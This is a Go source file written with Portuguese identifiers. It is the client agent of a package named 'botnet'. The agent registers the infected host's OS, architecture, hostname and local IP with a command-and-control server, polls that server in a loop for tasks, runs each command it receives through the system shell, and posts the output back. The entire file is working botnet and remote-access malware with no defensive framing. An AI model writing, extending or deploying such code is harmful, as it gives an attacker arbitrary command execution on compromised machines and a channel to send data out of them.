// cliente/principal.go
package main

import (
	"bytes"
	"encoding/json"
	"fmt"
	"net"
	"net/http"
	"os"
	"os/exec"
	"runtime"
	"time"

	"botnet/interno"
)

var (
	enderecoC2 string
	idBot      string
	intervalo  time.Duration
	nome       string
	inicio     time.Time
)

func init() {
	enderecoC2 = env("C2", "http://127.0.0.1:8080")
	intervalo = envDur("INTERVALO", 5*time.Second)
	nome = env("NOME", hostname())
	idBot = os.Getenv("BOT_ID")
	if idBot == "" {
		idBot = fmt.Sprintf("%s-%d", hostname(), os.Getpid())
	}
	inicio = time.Now()
}

func env(k, padrao string) string {
	if v := os.Getenv(k); v != "" {
		return v
	}
	return padrao
}

func envDur(k string, padrao time.Duration) time.Duration {
	v := os.Getenv(k)
	if v == "" {
		return padrao
	}
	d, err := time.ParseDuration(v)
	if err != nil {
		return padrao
	}
	return d
}

func hostname() string {
	h, err := os.Hostname()
	if err != nil || h == "" {
		return "desconhecido"
	}
	return h
}

func ipLocal() string {
	c, err := net.Dial("udp", "8.8.8.8:80")
	if err != nil {
		return ""
	}
	defer c.Close()
	if a, ok := c.LocalAddr().(*net.UDPAddr); ok {
		return a.IP.String()
	}
	return ""
}

func registrar() bool {
	reg := interno.Registro{
		ID:     idBot,
		SO:     runtime.GOOS,
		Arq:    runtime.GOARCH,
		Host:   nome,
		IP:     ipLocal(),
		Versao: runtime.Version(),
	}
	body, _ := json.Marshal(reg)
	resp, err := http.Post(enderecoC2+"/registrar", "application/json", bytes.NewReader(body))
	if err != nil {
		return false
	}
	resp.Body.Close()
	return resp.StatusCode == 200
}

func sinalizar() *interno.Tarefa {
	resp, err := http.Get(enderecoC2 + "/sinal?id=" + idBot)
	if err != nil {
		return nil
	}
	defer resp.Body.Close()
	if resp.StatusCode == 204 {
		return nil
	}
	var t interno.Tarefa
	if err := json.NewDecoder(resp.Body).Decode(&t); err != nil {
		return nil
	}
	return &t
}

func executar(cmd string) (string, string, int64) {
	ini := time.Now()
	var c *exec.Cmd
	if runtime.GOOS == "windows" {
		c = exec.Command("cmd", "/C", cmd)
	} else {
		c = exec.Command("sh", "-c", cmd)
	}
	out, err := c.CombinedOutput()
	ms := time.Since(ini).Milliseconds()
	if err != nil {
		return string(out), err.Error(), ms
	}
	return string(out), "", ms
}

func enviarResultado(t *interno.Tarefa, saida, errStr string, ms int64) {
	res := interno.Resultado{
		TarefaID: t.ID,
		BotID:    idBot,
		Saida:    saida,
		Erro:     errStr,
		Duracao:  ms,
	}
	body, _ := json.Marshal(res)
	resp, err := http.Post(enderecoC2+"/resultado", "application/json", bytes.NewReader(body))
	if err != nil {
		return
	}
	resp.Body.Close()
}

func main() {
	for !registrar() {
		time.Sleep(2 * time.Second)
	}
	for {
		if t := sinalizar(); t != nil {
			saida, errStr, ms := executar(t.Comando)
			enviarResultado(t, saida, errStr, ms)
		}
		time.Sleep(intervalo)
	}
}